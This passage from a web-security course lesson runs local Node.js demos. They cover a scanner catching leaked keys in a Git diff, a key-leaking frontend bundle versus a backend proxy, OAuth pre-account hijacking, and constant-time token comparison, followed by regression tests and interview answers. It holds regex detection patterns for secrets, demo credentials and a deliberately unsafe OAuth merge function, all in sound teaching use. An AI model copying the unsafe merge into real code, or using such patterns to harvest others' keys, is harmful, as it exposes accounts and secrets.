<div class="pitfall co-tieu-de"><p><strong>Trap — "Our app is just a small student project on a VPS — nobody knows our IP or admin URL, so hackers will not bother us."</strong> Attackers do not pick victims by hand; automated scanners sweep the entire public IPv4 space around the clock, knocking on every open port and probing paths like <code>/.env</code>, <code>/.git/config</code>, and <code>/admin</code> within hours of a fresh server going online. On GitHub, bots inspect every new public push regardless of whether the repo has zero stars or ten thousand. Security habits you skip on student projects become the exact bugs you ship during your OJT.</p></div>

<h3>Hands-on step by step: see a leaked key, an OAuth merge bug, and lock every fix with tests</h3>
<p>Let's turn those real incidents into code you can see and run right now. Remember the <strong>ethical rule from Lesson 0.8</strong>: every demonstration below runs <strong>100% locally inside Node.js on your own machine</strong> (using local <code>127.0.0.1</code> requests and simulated in-memory data) — never run secret scanners, brute-force scripts, or security probes against any repository, server, or domain you do not own or have written authorization to test.</p>
<p>All three scripts below run on <strong>Node.js 22+</strong> (Mac, Windows, or Linux) with <strong>zero external packages</strong> and <strong>no experimental flags needed</strong> (they use only built-in Web Standard <code>Request</code>/<code>Response</code>, <code>node:crypto</code>, and <code>node:test</code>).</p>

<h4>Step 1 — See how bots catch leaked keys and how a backend proxy hides them</h4>
<p>Save this script as <code>01-lo-khoa-va-proxy.mjs</code> and run <code>node 01-lo-khoa-va-proxy.mjs</code>. Part A simulates an automated scanner reading a leaked Git commit diff with three simple regular expressions (matching a PostgreSQL URI containing <code>user:password@</code>, a <code>NEXT_PUBLIC_*KEY=</code> assignment, and a Stripe-style payment secret key prefix such as <code>sk_test_…</code> or <code>sk_live_…</code>); Part B compares an unsafe frontend bundle (baking an API key like <code>NEXT_PUBLIC_*</code>) against a safe backend proxy route:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 1: Leaked API key in Git diff &amp; frontend bundle vs. safe backend proxy.</span>
<span class="tok-comment">// Uses Web Standard Request/Response built into Node 22+ (same model as Next.js Route Handlers).</span>

<span class="tok-comment">// Simulated server-side runtime secret (in production, read from process.env.GIF_API_KEY)</span>
const SERVER_GIF_API_KEY = 'DEMO_GIPHY_LIVE_KEY_9f8a7b6c5d4e3f2a';

<span class="tok-comment">// Simulated third-party GIF catalog (all local, no external internet calls)</span>
const fakeUpstreamCatalog = [
  { id: 'gif-1', tag: 'cat', title: 'Coding Cat Typing Fast' },
  { id: 'gif-2', tag: 'bug', title: 'Fixing Bug At 2AM' },
];

<span class="tok-comment">// --- PART A: Simulated automated scanner checking a public Git commit diff ---</span>
const leakedCommitDiff = [
  'diff --git a/.env b/.env',
  '+DATABASE_URL=postgres://app:SuperSecret2026@db.internal:5432/labflow',
  '+NEXT_PUBLIC_GIPHY_API_KEY=' + SERVER_GIF_API_KEY,
  '+STRIPE_SECRET_KEY=sk_test_demo_000000000000000000000000',
].join('&#92;n');

const secretPatterns = [
  { name: 'Postgres URI with password', regex: /postgres:&#92;/&#92;/[^:&#92;s]+:[^@&#92;s]+@/ },
  { name: 'Publicly prefixed API key', regex: /NEXT_PUBLIC_[A-Z0-9_]*KEY=[A-Za-z0-9_-]{12,}/ },
  { name: 'Payment secret key prefix', regex: /sk_(live|test)_[A-Za-z0-9_]{16,}/ },
];

console.log('=== PART A: How bots spot leaked keys in a public commit (in milliseconds) ===');
for (const line of leakedCommitDiff.split('&#92;n')) {
  for (const rule of secretPatterns) {
    if (rule.regex.test(line)) {
      <span class="tok-comment">// Intentionally truncated to 48 chars in this simplified demo so we do not print the full secret</span>
      console.log('[ALERT] ' + rule.name + ' matched -&gt; ' + line.slice(0, 48) + '...');
    }
  }
}

<span class="tok-comment">// --- PART B: Route handler comparing unsafe client bundle vs. safe backend proxy ---</span>
function handleRequest(req) {
  const url = new URL(req.url);

  <span class="tok-comment">// UNSAFE: key baked into public frontend JavaScript (like NEXT_PUBLIC_* at build time)</span>
  if (url.pathname === '/unsafe/app.bundle.js') {
    return new Response(
      'const GIF_KEY = "' + SERVER_GIF_API_KEY + '"; fetch("https://api.example/gifs?key=" + GIF_KEY);',
      { status: 200, headers: { 'Content-Type': 'application/javascript' } },
    );
  }

  <span class="tok-comment">// SAFE: frontend bundle contains ONLY our own backend route, zero secrets</span>
  if (url.pathname === '/safe/app.bundle.js') {
    return new Response('fetch("/api/v1/gifs?q=cat").then((r) =&gt; r.json());', {
      status: 200,
      headers: { 'Content-Type': 'application/javascript' },
    });
  }

  <span class="tok-comment">// SAFE: backend proxy keeps the secret on the server and returns filtered results</span>
  <span class="tok-comment">// (In production, also add rate limiting, auth if possible, q length/char validation, and server-side Map/Redis cache)</span>
  if (url.pathname === '/api/v1/gifs') {
    const q = (url.searchParams.get('q') || '').trim().toLowerCase();
    <span class="tok-comment">// Server uses SERVER_GIF_API_KEY internally when calling upstream; never sends it to client</span>
    const items = fakeUpstreamCatalog.filter((item) =&gt; item.tag.includes(q));
    return Response.json(
      { query: q, count: items.length, items },
      <span class="tok-comment">// Cache-Control: public lets browsers/CDNs reuse this non-private response for 60s</span>
      { status: 200, headers: { 'Cache-Control': 'public, max-age=60' } },
    );
  }

  return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
}

console.log('&#92;n=== PART B: Browser view — unsafe bundle vs. safe backend proxy ===');

<span class="tok-comment">// 1. Anyone opening DevTools / curl on the unsafe bundle reads the key</span>
const unsafeJs = await handleRequest(new Request('http://127.0.0.1/unsafe/app.bundle.js')).text();
const extracted = unsafeJs.match(/DEMO_GIPHY_[A-Za-z0-9_]+/);
console.log('Unsafe bundle contains key? -&gt;', Boolean(extracted), '| stolen:', extracted ? extracted[0] : 'none');

<span class="tok-comment">// 2. Safe bundle has zero keys; browser calls backend proxy instead</span>
const safeJs = await handleRequest(new Request('http://127.0.0.1/safe/app.bundle.js')).text();
console.log('Safe bundle contains key?   -&gt;', safeJs.includes(SERVER_GIF_API_KEY));

const proxyRes = handleRequest(new Request('http://127.0.0.1/api/v1/gifs?q=cat'));
const proxyBody = await proxyRes.json();
console.log('Backend proxy HTTP status   -&gt;', proxyRes.status, '| Cache-Control:', proxyRes.headers.get('cache-control'));
console.log('Backend proxy JSON response -&gt;', JSON.stringify(proxyBody));
console.log('Key leaked in JSON body?    -&gt;', JSON.stringify(proxyBody).includes(SERVER_GIF_API_KEY));</code></pre>
<div class="out">=== PART A: How bots spot leaked keys in a public commit (in milliseconds) ===
[ALERT] Postgres URI with password matched -&gt; +DATABASE_URL=postgres://app:SuperSecret2026@db....
[ALERT] Publicly prefixed API key matched -&gt; +NEXT_PUBLIC_GIPHY_API_KEY=DEMO_GIPHY_LIVE_KEY_9...
[ALERT] Payment secret key prefix matched -&gt; +STRIPE_SECRET_KEY=sk_test_demo_0000000000000000...

=== PART B: Browser view — unsafe bundle vs. safe backend proxy ===
Unsafe bundle contains key? -&gt; true | stolen: DEMO_GIPHY_LIVE_KEY_9f8a7b6c5d4e3f2a
Safe bundle contains key?   -&gt; false
Backend proxy HTTP status   -&gt; 200 | Cache-Control: public, max-age=60
Backend proxy JSON response -&gt; {"query":"cat","count":1,"items":[{"id":"gif-1","tag":"cat","title":"Coding Cat Typing Fast"}]}
Key leaked in JSON body?    -&gt; false</div>
<p>Look at Part A and Part B together: it took less than ten lines of regular expressions to spot three leaked secrets instantly, and one line to extract the baked key out of <code>/unsafe/app.bundle.js</code>. Note that Part A is only a simplified simulation and intentionally truncates each alert line to 48 characters so the demo does not print the whole secret — real bots run hundreds of patterns plus randomness (entropy) scoring and automatically test extracted keys against provider APIs. On the proxy side, moving the key behind <code>/api/v1/gifs</code> keeps the secret off the browser, but <strong>an open, unthrottled proxy alone does not stop quota abuse</strong> (attackers can simply flood your proxy endpoint instead of stealing the key): in production, pair the proxy with rate limiting (such as <code>express-rate-limit</code>), require user authentication whenever possible, validate and constrain the <code>q</code> query parameter, and configure spending caps and billing alerts on the third-party provider. Also note what <code>Cache-Control: public, max-age=60</code> actually does: it allows browsers and CDNs to reuse the HTTP response for 60 seconds — if you want to reduce calls to the upstream third-party API across different users, add a dedicated server-side cache (such as an in-memory <code>Map</code> with TTL or Redis), and remember that <code>public</code> must only be used for non-private data.</p>

<h4>Step 2 — Reproduce OAuth pre-account hijacking and constant-time token comparison</h4>
<p>Save this script as <code>02-so-bi-mat-va-oauth.mjs</code> and run <code>node 02-so-bi-mat-va-oauth.mjs</code>. It recreates both halves of real Incident 2 from the student production log: first watching an attacker's pre-registered password suddenly start working after the victim signs in with Google, then fixing it; and second comparing an internal secret token safely with <code>crypto.timingSafeEqual</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 2: Two subtle real-world backend bugs — OAuth pre-account hijacking &amp; unsafe token comparison.</span>
<span class="tok-comment">// Uses only Node's built-in node:crypto (no npm install).</span>

import crypto from 'node:crypto';

<span class="tok-comment">// --- PART A: OAuth pre-account hijacking (merging into an unverified email account) ---</span>
function createInitialUsers() {
  <span class="tok-comment">// Attacker pre-registered victim's email BEFORE the real owner signed up.</span>
  <span class="tok-comment">// Account is unverified, so normal login is blocked for now.</span>
  return new Map([
    [
      'lan@fpt.edu.vn',
      {
        email: 'lan@fpt.edu.vn',
        <span class="tok-comment">// Simulated placeholder; in production store a real bcrypt/argon2 hash (Chapter 4.1)</span>
        passwordHash: 'hash_of_attacker_password',
        emailVerified: false,
        oauthProviders: [],
      },
    ],
  ]);
}

function loginWithPassword(users, email, passwordHash) {
  const user = users.get(email);
  if (!user) return { ok: false, reason: 'USER_NOT_FOUND' };
  if (!user.emailVerified) return { ok: false, reason: 'EMAIL_NOT_VERIFIED' };
  if (!user.passwordHash) return { ok: false, reason: 'PASSWORD_LOGIN_DISABLED' };
  <span class="tok-comment">// Simulated; in production use bcrypt/argon2 verify (Chapter 4.1), never compare hash strings directly with !==</span>
  if (user.passwordHash !== passwordHash) return { ok: false, reason: 'WRONG_PASSWORD' };
  return { ok: true, reason: 'LOGGED_IN' };
}

<span class="tok-comment">// UNSAFE: marks emailVerified = true on OAuth login, but KEEPS the old unverified password</span>
function mergeOAuthUnsafe(users, email, provider) {
  const user = users.get(email);
  user.emailVerified = true;
  user.oauthProviders.push(provider);
}

<span class="tok-comment">// SAFE: only merge when the OAuth provider asserts email_verified === true;</span>
<span class="tok-comment">// wipe unverified local password AND revoke all existing sessions/tokens of the old account</span>
function mergeOAuthSafe(users, email, provider) {
  const user = users.get(email);
  if (!user.emailVerified) {
    user.passwordHash = null;
  }
  user.emailVerified = true;
  user.oauthProviders.push(provider);
}

console.log('=== PART A: OAuth pre-account hijacking ===');
const unsafeDb = createInitialUsers();
console.log('1. Before victim uses Google, attacker tries password -&gt;', JSON.stringify(loginWithPassword(unsafeDb, 'lan@fpt.edu.vn', 'hash_of_attacker_password')));
mergeOAuthUnsafe(unsafeDb, 'lan@fpt.edu.vn', 'google');
console.log('2. [UNSAFE] After victim signs in with Google, attacker tries password -&gt;', JSON.stringify(loginWithPassword(unsafeDb, 'lan@fpt.edu.vn', 'hash_of_attacker_password')));

const safeDb = createInitialUsers();
mergeOAuthSafe(safeDb, 'lan@fpt.edu.vn', 'google');
console.log('3. [SAFE]   After victim signs in with Google, attacker tries password -&gt;', JSON.stringify(loginWithPassword(safeDb, 'lan@fpt.edu.vn', 'hash_of_attacker_password')));

<span class="tok-comment">// --- PART B: Constant-time secret comparison (avoiding === timing leak) ---</span>
export function safeTokenEqual(provided, expected) {
  if (typeof provided !== 'string' || typeof expected !== 'string') return false;
  const a = Buffer.from(provided, 'utf8');
  const b = Buffer.from(expected, 'utf8');
  <span class="tok-comment">// Constant-time when byte lengths match; returning early here can leak length,</span>
  <span class="tok-comment">// so use fixed-length tokens or compare SHA-256 / HMAC digests if length is sensitive</span>
  if (a.length !== b.length) return false;
  return crypto.timingSafeEqual(a, b);
}

const INTERNAL_TOKEN = 'int_tok_84f9e2c1a7b3d605';
console.log('&#92;n=== PART B: Constant-time comparison with crypto.timingSafeEqual ===');
console.log('Exact token match     -&gt;', safeTokenEqual('int_tok_84f9e2c1a7b3d605', INTERNAL_TOKEN));
console.log('Wrong last character  -&gt;', safeTokenEqual('int_tok_84f9e2c1a7b3d609', INTERNAL_TOKEN));
console.log('Different byte length -&gt;', safeTokenEqual('short', INTERNAL_TOKEN));</code></pre>
<div class="out">=== PART A: OAuth pre-account hijacking ===
1. Before victim uses Google, attacker tries password -&gt; {"ok":false,"reason":"EMAIL_NOT_VERIFIED"}
2. [UNSAFE] After victim signs in with Google, attacker tries password -&gt; {"ok":true,"reason":"LOGGED_IN"}
3. [SAFE]   After victim signs in with Google, attacker tries password -&gt; {"ok":false,"reason":"PASSWORD_LOGIN_DISABLED"}

=== PART B: Constant-time comparison with crypto.timingSafeEqual ===
Exact token match     -&gt; true
Wrong last character  -&gt; false
Different byte length -&gt; false</div>
<p>In production, wiping <code>passwordHash = null</code> on an unverified local account is only one piece of safe OAuth account merging — always enforce two additional guardrails:</p>
<ul>
  <li><strong>Only auto-merge by email when the OAuth provider asserts <code>email_verified: true</code>:</strong> never trust an unverified email returned by a third-party identity provider (and still apply the verified vs. unverified check on your local account).</li>
  <li><strong>Revoke all existing sessions and tokens of the old account upon merge:</strong> invalidate active sessions, refresh tokens, and password-reset tokens tied to the pre-existing account so an attacker who created or held access to it cannot stay logged in.</li>
</ul>
<div class="callout ok"><strong>Quick syntax note — why <code>Buffer.from(...)</code> and <code>crypto.timingSafeEqual(a, b)</code>?</strong>
<p>A normal JavaScript <code>===</code> compares strings byte by byte and <em>stops immediately</em> on the first byte that does not match. Over thousands of fast requests, an attacker can measure tiny timing differences (a <strong>timing side-channel</strong>) to guess a secret token one character at a time. <code>Buffer.from(str, 'utf8')</code> turns each string into raw UTF-8 bytes, and <code>crypto.timingSafeEqual(a, b)</code> runs in <strong>constant time when both buffers have equal byte length</strong>. Because <code>timingSafeEqual</code> throws a <code>RangeError</code> if lengths differ, you must guard with <code>if (a.length !== b.length) return false;</code> first — and because returning early on mismatched lengths can still leak the secret's length, always use fixed-length random tokens, or hash both sides with SHA-256 / HMAC before comparing so lengths always match.</p></div>

<h4>Step 3 — Lock all three defenses with an automated test suite</h4>
<p>Save this file as <code>03-kiem-tra-loi-sinh-vien.mjs</code> and run <code>node --test --test-reporter=spec 03-kiem-tra-loi-sinh-vien.mjs</code>. Just like in Lesson 0.8, a security fix is only finished once an automated test proves it cannot regress:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 3: Automated security regression tests locking all three fixes.</span>
<span class="tok-comment">// Run with: node --test --test-reporter=spec 03-kiem-tra-loi-sinh-vien.mjs</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';

function safeTokenEqual(provided, expected) {
  if (typeof provided !== 'string' || typeof expected !== 'string') return false;
  const a = Buffer.from(provided, 'utf8');
  const b = Buffer.from(expected, 'utf8');
  if (a.length !== b.length) return false;
  return crypto.timingSafeEqual(a, b);
}

function mergeOAuthSafe(user, provider) {
  if (!user.emailVerified) {
    user.passwordHash = null;
  }
  user.emailVerified = true;
  user.oauthProviders.push(provider);
  return user;
}

function checkFrontendBundleHasNoSecrets(bundleCode) {
  const forbidden = [/DEMO_GIPHY_[A-Za-z0-9_]+/, /sk_(live|test)_[A-Za-z0-9_]{16,}/, /postgres:&#92;/&#92;/[^:&#92;s]+:[^@&#92;s]+@/];
  return forbidden.every((pattern) =&gt; !pattern.test(bundleCode));
}

test('frontend bundle never embeds server API keys', () =&gt; {
  const safeBundle = 'fetch("/api/v1/gifs?q=cat").then((r) =&gt; r.json());';
  const leakyBundle = 'const key = "DEMO_GIPHY_LIVE_KEY_9f8a7b6c5d4e3f2a";';
  assert.equal(checkFrontendBundleHasNoSecrets(safeBundle), true);
  assert.equal(checkFrontendBundleHasNoSecrets(leakyBundle), false);
});

test('merging OAuth into an unverified account clears the pre-registered password', () =&gt; {
  const account = {
    email: 'lan@fpt.edu.vn',
    passwordHash: 'hash_of_attacker_password',
    emailVerified: false,
    oauthProviders: [],
  };
  mergeOAuthSafe(account, 'google');
  assert.equal(account.emailVerified, true);
  assert.equal(account.passwordHash, null);
});

test('safeTokenEqual accepts exact token and safely rejects wrong or shorter tokens', () =&gt; {
  const secret = 'int_tok_84f9e2c1a7b3d605';
  assert.equal(safeTokenEqual(secret, secret), true);
  assert.equal(safeTokenEqual('int_tok_84f9e2c1a7b3d600', secret), false);
  assert.equal(safeTokenEqual('short', secret), false);
  assert.equal(safeTokenEqual(undefined, secret), false);
});</code></pre>
<div class="out">✔ frontend bundle never embeds server API keys (0.523125ms)
✔ merging OAuth into an unverified account clears the pre-registered password (0.08ms)
✔ safeTokenEqual accepts exact token and safely rejects wrong or shorter tokens (0.088458ms)
ℹ tests 3
ℹ suites 0
ℹ pass 3
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 62.705958</div>

<h4>How engineers detect these issues (manual checks &amp; real tools)</h4>
<ul>
  <li><strong>Checking your own frontend bundle manually:</strong> open Chrome DevTools → <em>Network</em> and <em>Sources</em> tabs, press Ctrl/Cmd+Shift+F, and search for your API key prefix or <code>API_KEY</code>. If it shows up in any <code>.js</code> file loaded by the browser, every visitor already has it.</li>
  <li><strong>Checking your Git history manually:</strong> run <code>git log --all --full-history -- .env</code> on your own repository to verify no teammate ever committed <code>.env</code> in an older commit.</li>
  <li><strong>Automated tools used in real teams:</strong> <strong>gitleaks</strong> (local pre-commit &amp; CI secret scanner, Chapter 7), <strong>GitHub Secret Scanning &amp; Push Protection</strong> (blocks a push containing known key formats before it lands on GitHub), <strong>npm audit</strong> and <strong>Dependabot / Renovate</strong> (flags vulnerable direct and transitive packages, Chapter 8), and <strong>OWASP Dependency-Check</strong> (popular for Java/Maven/Spring Boot builds).</li>
</ul>

<h4>On the Spring Boot / Java side</h4>
<p>If you also write Java / Spring Boot backends (for example in school courses or enterprise OJT teams), the exact same two defenses apply — keep secrets in runtime environment variables injected via <code>@Value</code> (never hardcoded in <code>application.properties</code> committed to Git) and compare internal tokens using Java's built-in constant-time <code>MessageDigest.isEqual</code> (this snippet is illustrative only and is not executed in this lesson; it has the same behavior as Demo 1 and Demo 2 above):</p>
<pre><code class="language-java"><span class="tok-comment">// Illustrative Spring Boot controller (not executed in this lesson; same logic as Demos 1 &amp; 2).</span>
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import org.springframework.beans.factory.annotation.Value;
import org.springframework.http.HttpStatus;
import org.springframework.http.ResponseEntity;
import org.springframework.web.bind.annotation.*;

@RestController
@RequestMapping("/api/v1")
public class SafeProxyController {

    <span class="tok-comment">// Reads GIF_API_KEY from server runtime environment — never sent to browser or Git</span>
    @Value("&#36;{GIF_API_KEY}")
    private String gifApiKey;

    @Value("&#36;{INTERNAL_ROLE_TOKEN}")
    private String expectedInternalToken;

    @PostMapping("/internal/role")
    public ResponseEntity&lt;String&gt; updateRole(
            @RequestHeader(value = "X-Internal-Token", required = false) String providedToken) {
        if (providedToken == null) {
            return ResponseEntity.status(HttpStatus.UNAUTHORIZED).body("MISSING_TOKEN");
        }
        byte[] a = providedToken.getBytes(StandardCharsets.UTF_8);
        byte[] b = expectedInternalToken.getBytes(StandardCharsets.UTF_8);
        <span class="tok-comment">// Constant-time when lengths match (early return can leak length, so use fixed-length tokens or SHA-256/HMAC digests)</span>
        if (!MessageDigest.isEqual(a, b)) {
            return ResponseEntity.status(HttpStatus.FORBIDDEN).body("INVALID_TOKEN");
        }
        return ResponseEntity.ok("ROLE_UPDATED");
    }
}</code></pre>
<p><em>Quick Java syntax note:</em> <code>@Value("&#36;{GIF_API_KEY}")</code> tells Spring Boot to inject the runtime environment variable <code>GIF_API_KEY</code> at startup without putting the real key in source code, and <code>MessageDigest.isEqual(a, b)</code> performs a byte-array comparison in constant time <em>when both arrays have the same length</em> — the Java equivalent of Node's <code>crypto.timingSafeEqual</code> (because it returns <code>false</code> early when lengths differ, length can still leak; use fixed-length tokens or compare SHA-256 / HMAC digests of both values).</p>

<h3>How to study this course without getting lost — a 4-stage roadmap</h3>
<p>Web security looks huge from the outside — SQLi, XSS, CSRF, SSRF, JWT, CSP, RBAC, Docker secrets, npm supply chain, SIEM logs. Students get overwhelmed when they try to memorize random tricks out of order. Instead, treat all 11 chapters as <strong>four connected stages</strong>, like climbing a trail with four basecamps:</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-9-bat-dau-khi-khong-co-a2.webp" alt="Illustration of a four-stage winding study trail rising through four milestone camps from a starter workbench to a fortified web castle."></p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Stage 1 · Foundation &amp; Stopping Input Attacks (Section 0 + Chapters 1–2)</div><div class="lz-nsub">Launch your safe Docker lab (<a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">0.1</a>), learn 20-minute threat modelling (<a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">0.2</a>), then master SQL/NoSQL/Command Injection (Ch 1) and XSS/DOMPurify/CSP (Ch 2). Everyday example: stopping a search box or comment from tricking your database or running scripts in another user's browser — goal: never let untrusted input turn into executable code.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Stage 2 · Locking Every Door &amp; Browser Boundary (Chapters 3–5)</div><div class="lz-nsub">Master OWASP #1 Broken Access Control (IDOR, RBAC, mass assignment, authz matrix tests — Ch 3), solid Authentication &amp; Sessions (bcrypt/argon2, HttpOnly/SameSite cookies, JWT traps, brute-force &amp; MFA — Ch 4), and Browser Defenses (CSRF, CORS, clickjacking, security headers — Ch 5). Everyday example: stopping someone from changing <code>/orders/101</code> to <code>/orders/102</code> to read another customer's receipt, keeping login sessions safe, and blocking fake sites from submitting forms on a user's behalf (no need to know these acronyms yet — every chapter teaches them from scratch).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Stage 3 · Server Internals, Secrets &amp; Supply Chain (Chapters 6–8)</div><div class="lz-nsub">Close server-side traps: SSRF, safe file uploads, dangerous XML/YAML parsers, ReDoS (Ch 6); Secrets in <code>.env</code>, Git history, Docker images, CI logs, and frontend bundles (Ch 7); and npm Supply Chain, malicious packages, Dependabot &amp; SBOM (Ch 8). Everyday example: stopping an avatar URL feature from tricking your server into reading internal cloud secrets, blocking disguised script uploads, and catching leaked keys or poisoned packages (every term is explained from zero when you reach that chapter).</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Stage 4 · Operations, Code Review &amp; Capstone (Chapters 9–11)</div><div class="lz-nsub">Build detection &amp; survival habits: safe logging, spotting attack spikes, incident response, offline backups (Ch 9); real security checklists, ZAP/Semgrep/CodeQL scanners, and interview prep (Ch 10); then break, patch, test, and report 10 vulnerabilities in the Capstone app (Ch 11). Everyday example: noticing an automated attack spike in logs at 2 a.m., reviewing a pull request with a security checklist, and shipping a clean vulnerability report.</div></div></div>
</div>

<h4>Your repeatable 4-step rhythm for every lesson (so knowledge actually sticks)</h4>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1 · 10 min</span><span class="lz-t">Read &amp; draw the boundary</span><span class="lz-d">Identify where untrusted input enters and which asset would be harmed if that check failed.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2 · 15 min</span><span class="lz-t">Run &amp; break locally</span><span class="lz-d">Run the lesson's script or local Docker lab on <code>127.0.0.1</code> and watch the vulnerability fire with your own eyes.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3 · 15 min</span><span class="lz-t">Patch &amp; run a green test</span><span class="lz-d">Apply the real fix, re-run the attack payload to watch it fail, and confirm the regression test passes.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4 · End of chapter</span><span class="lz-t">Lab + Milestone + Quiz</span><span class="lz-d">Complete the end-of-chapter Lab and 8-question scenario Quiz (for example <code>0.3</code> / <code>0.4</code> in Section 0, and <code>x.5</code> / <code>x.6</code> from Chapter 1 onward) to harden your course-long project.</span></div>
</div>

<h4>Pick the weekly pace that matches your current situation</h4>
<table>
  <thead>
    <tr><th>Your current situation</th><th>Recommended pace</th><th>How to get the most value without burning out</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Starting from zero</strong> (university student with regular classes)</td><td>2 lessons/week (~3–4 hours/week)</td><td>Go strictly in order: 0.8 → 0.9 → 0.1 → 0.2 → Lab 0.3 → Quiz 0.4, then Ch 1 through Ch 11. Never skip running the local demo scripts.</td></tr>
    <tr><td><strong>Building SWP391 or a live personal project right now</strong></td><td>2–3 lessons/week + immediate repo audit</td><td>Keep the chapter order, and right after finishing each chapter run its checklist against your own repo — prioritize Ch 1 (Injection), Ch 3 (Access Control), Ch 4 (Auth), and Ch 7 (Secrets).</td></tr>
    <tr><td><strong>Preparing for OJT / Fresher interviews soon</strong></td><td>3–4 lessons/week (focus core + Ch 10)</td><td>Complete Stages 1–2 plus Ch 7–8 thoroughly, rehearse every lesson's "What interviewers will ask" out loud, and finish <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">Lesson 10.4</a> before interview week.</td></tr>
  </tbody>
</table>

<p><strong>What you should know before starting (prerequisites):</strong> You do not need any prior security background — every security concept in this course is taught from scratch. To follow the hands-on code and labs smoothly, you should know basic <strong>Node.js / Express</strong> (see <a href="/courses/nodejs">Node.js</a>) and basic <strong>HTML / JavaScript</strong> (<a href="/courses/web-foundations">Web Foundations</a>), plus basic <strong>Git</strong> (<a href="/courses/git">Git &amp; GitHub</a>). It also helps to skim <a href="/courses/docker">Docker</a> before <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a> (since 0.1 launches your local practice app inside a Docker container right away) and <a href="/courses/authentication">Authentication</a> before Chapter 4.</p>
<p><strong>Optional deeper reads on this site:</strong> Whenever you want to go further into an adjacent engineering skill alongside or after this course, these companion courses connect directly:</p>
<ul>
  <li><a href="/courses/git">Git &amp; GitHub</a> — deeper practice alongside Chapter 7 when cleaning leaked history and setting up branch protection.</li>
  <li><a href="/courses/docker">Docker</a> — deeper practice alongside Lesson 0.1 and Chapter 7 for running local labs safely and keeping secrets out of image layers.</li>
  <li><a href="/courses/authentication">Authentication</a> — deep dive alongside Chapter 4 into OAuth 2.0, OIDC, sessions, and passkeys.</li>
  <li><a href="/courses/threat-modeling">Threat Modeling &amp; Secure Design</a> — deep dive after Lesson 0.2 into STRIDE and secure architecture.</li>
  <li><a href="/courses/devsecops">DevSecOps: Security in CI/CD</a> &amp; <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a> — natural next steps after Chapters 8–10 when automating scanners and handling production incidents.</li>
  <li><a href="/courses/nodejs">Node.js</a> &amp; <a href="/courses/spring-boot">Spring Boot</a> — deepen your main backend frameworks so secure patterns become second nature.</li>
</ul>

<h3>How companies do this in practice</h3>
<p>Real engineering teams know that humans will eventually make mistakes — someone will mistype a <code>.gitignore</code> line, forget a patch, or miss an edge case in OAuth. Instead of relying on "be more careful", mature teams build <strong>automated guardrails and clear incident playbooks</strong> around five habits:</p>
<ol>
  <li><strong>Stop secrets before they leave the laptop:</strong> pre-commit hooks (such as <code>gitleaks</code>) plus GitHub Push Protection block commits that match API key patterns before the push even succeeds.</li>
  <li><strong>Separate build-time config from runtime secrets:</strong> CI builds one generic Docker image without secrets; secrets are injected only at container startup from a secret manager (or protected runtime env), so rotating a key is a quick restart rather than an emergency code change.</li>
  <li><strong>Automate dependency triage with clear SLAs:</strong> Dependabot or Renovate opens pull requests automatically, and critical CVEs in public-facing frameworks (like Equifax's Struts or Log4Shell) trigger an urgent patch window rather than sitting in a backlog for months.</li>
  <li><strong>Run blameless post-mortems:</strong> whenever a bug or near-miss is caught (even in code review, like Incident 2 above), the team writes a short note — <em>symptom, root cause, fix, regression test added, lesson learned</em> — so the entire team avoids repeating that exact class of bug.</li>
  <li><strong>Follow a secret-leak incident runbook when a key has already leaked:</strong> revoke the exposed key → rotate to a new secret → inspect provider usage logs across the entire exposure window → assess what data was read or modified → scrub Git history → write the post-mortem. And if personal or customer data was exposed (as in Equifax or Uber), follow legal and organizational breach-notification duties to inform affected users and regulators promptly rather than hiding the incident.</li>
</ol>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>"Can you name a major real-world web breach and explain what developers should learn from it?"</strong><br><em>Concise winning answer:</em> Take <strong>Equifax (2017, CVE-2017-5638)</strong> or <strong>Log4Shell (2021, CVE-2021-44228)</strong>. Equifax left an Apache Struts 2 remote-code-execution flaw unpatched on a public portal for over two months while an expired TLS inspection certificate blinded monitoring, exposing data of ~147 million consumers. Log4Shell showed that even a <em>transitive dependency</em> (a logging library pulled in indirectly) can turn untrusted HTTP headers into RCE. Developer lesson: maintain an accurate dependency inventory/SBOM, patch critical CVEs fast, and verify monitoring alerts actually work.</li>
  <li><strong>"Why shouldn't you compare an API key, internal token, or webhook signature with <code>===</code>? How do you compare them safely?"</strong><br><em>Concise winning answer:</em> Plain <code>===</code> stops as soon as it finds the first mismatched character, creating tiny timing differences (a timing side-channel) that attackers can measure statistically to guess secrets byte by byte. Instead, use a constant-time comparison: in Node.js convert both strings to UTF-8 <code>Buffer</code>s, check equal byte length first (so it does not throw <code>RangeError</code>), and call <code>crypto.timingSafeEqual(a, b)</code>; in Java/Spring Boot use <code>MessageDigest.isEqual(a, b)</code>. Crucially, both functions are constant-time <em>when byte lengths match</em> — returning <code>false</code> early on mismatched length can still leak secret length, so generate fixed-length tokens or compare SHA-256 / HMAC digests of both inputs.</li>
